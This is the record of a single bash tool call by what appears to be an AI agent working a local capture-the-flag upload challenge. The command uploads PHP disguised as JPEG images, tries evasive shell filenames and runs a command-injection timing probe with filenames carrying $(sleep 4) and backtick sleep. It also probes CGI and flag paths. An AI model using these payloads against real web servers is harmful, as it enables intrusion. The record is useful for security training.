# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/xb || exit 1\nU=http://127.0.0.1:32975\nprintf '===== A. pure-PHP content named .jpg (structure check?) =====\\n'\nprintf '\u003c?php echo 123; ?\u003e' \u003e notimg.jpg\ncurl -s -m 15 -F 'userfile=@notimg.jpg;type=image/jpeg' -F 'submit=Upload Image' $U/index.php | tr -d '\\r' | grep -Eo \"href='[^']*'|Invalid Image file\"\nprintf '\\n===== B. real PNG content with type=image/jpeg =====\\n'\ncurl -s -m 15 -F 'userfile=@t.png;type=image/jpeg;filename=mimetest.jpg' -F 'submit=Upload Image' $U/index.php | tr -d '\\r' | grep -Eo \"href='[^']*'|Invalid Image file\"\nprintf '\\n===== C. filename with space / trailing dot / semicolon =====\\n'\nfor n in 'shell.jpg ' 'shell.jpg.' 'shell.php.jpg.' 'shell%00.php.jpg'; do\n  real=$(printf '%b' \"$n\")\n  cp shell.php.jpg \"$real\" 2\u003e/dev/null || cp shell.php.jpg \"$n\"\n  f=\"$n\"; [ -f \"$n\" ] \u0026\u0026 f=\"$n\" || f=\"$real\"\n  out=$(curl -s -m 15 -F \"userfile=@${f};type=image/jpeg\" -F 'submit=Upload Image' $U/index.php | tr -d '\\r' | grep -Eo \"href='[^']*'|Invalid Image file\")\n  printf 'name=%-18q =\u003e %s\\n' \"$n\" \"$out\"\ndone\nprintf '\\n===== D. command-injection timing probe =====\\n'\ncp base.jpg 'x$(sleep 4).jpg'\nstart=$(date +%s%N)\ncurl -s -o /dev/null -m 30 -F 'userfile=@x$(sleep 4).jpg;type=image/jpeg' -F 'submit=Upload Image' $U/index.php\nend=$(date +%s%N)\necho \"dollar_paren_ms=$(( (end-start)/1000000 ))\"\ncp base.jpg 'y`sleep 4`.jpg'\nstart=$(date +%s%N)\ncurl -s -o /dev/null -m 30 -F 'userfile=@y`sleep 4`.jpg;type=image/jpeg' -F 'submit=Upload Image' $U/index.php\nend=$(date +%s%N)\necho \"backtick_ms=$(( (end-start)/1000000 ))\"\nprintf '\\n===== E. misc paths =====\\n'\nfor p in /cgi-bin/printenv /cgi-bin/test-cgi /upload/flag /upload/flag.txt /upload/index.html /icons/ /server-info; do\n  printf '%-22s ' \"$p\"\n  curl -s -o /dev/null -w 'code=%{http_code} type=%{content_type} size=%{size_download}\\n' \"$U$p\"\ndone\nprintf '\\n===== END =====\\n'","directly_call_reason":"判定结构校验真实性与命令注入时序特征，探测 CGI 与上传目录附属文件","identifier":"structure_and_cmdinj_probe","timeout":120},"identifier":"structure_and_cmdinj_probe"}
```

